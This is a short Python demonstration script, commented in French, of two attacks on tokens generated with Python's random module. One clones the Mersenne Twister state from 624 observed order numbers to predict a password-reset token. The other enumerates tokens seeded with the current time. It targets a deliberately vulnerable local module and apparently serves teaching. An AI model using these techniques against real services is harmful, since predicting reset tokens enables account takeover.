# Démo des attaques contre le module random de Python.
import time

import mt_cracker
import vulnerable_tokens

print("=== Attaque 1 : prédire un jeton à partir de 624 numéros publics ===")
observed = [vulnerable_tokens.next_order_number() for _ in range(624)]
print("Numéros observés par l'attaquant : 624 (ex. :", observed[:3], "...)")
start = time.perf_counter()
clone = mt_cracker.clone_from_outputs(observed)
ms = (time.perf_counter() - start) * 1000
predicted = f"{clone.getrandbits(128):032x}"
real = vulnerable_tokens.new_reset_token()
print(f"Jeton prédit : {predicted}  (calculé en {ms:.1f} ms)")
print(f"Jeton réel   : {real}")
print("Identiques ?", predicted == real)

print()
print("=== Attaque 2 : graine = int(time.time()) ===")
request_time = int(time.time())
victim = vulnerable_tokens.token_seeded_with_time(request_time)
candidates = mt_cracker.candidates_around_time(request_time + 20, 60, vulnerable_tokens.token_seeded_with_time)
print("Jetons candidats à essayer :", len(candidates))
print("Le vrai jeton est dans la liste ?", victim in candidates)
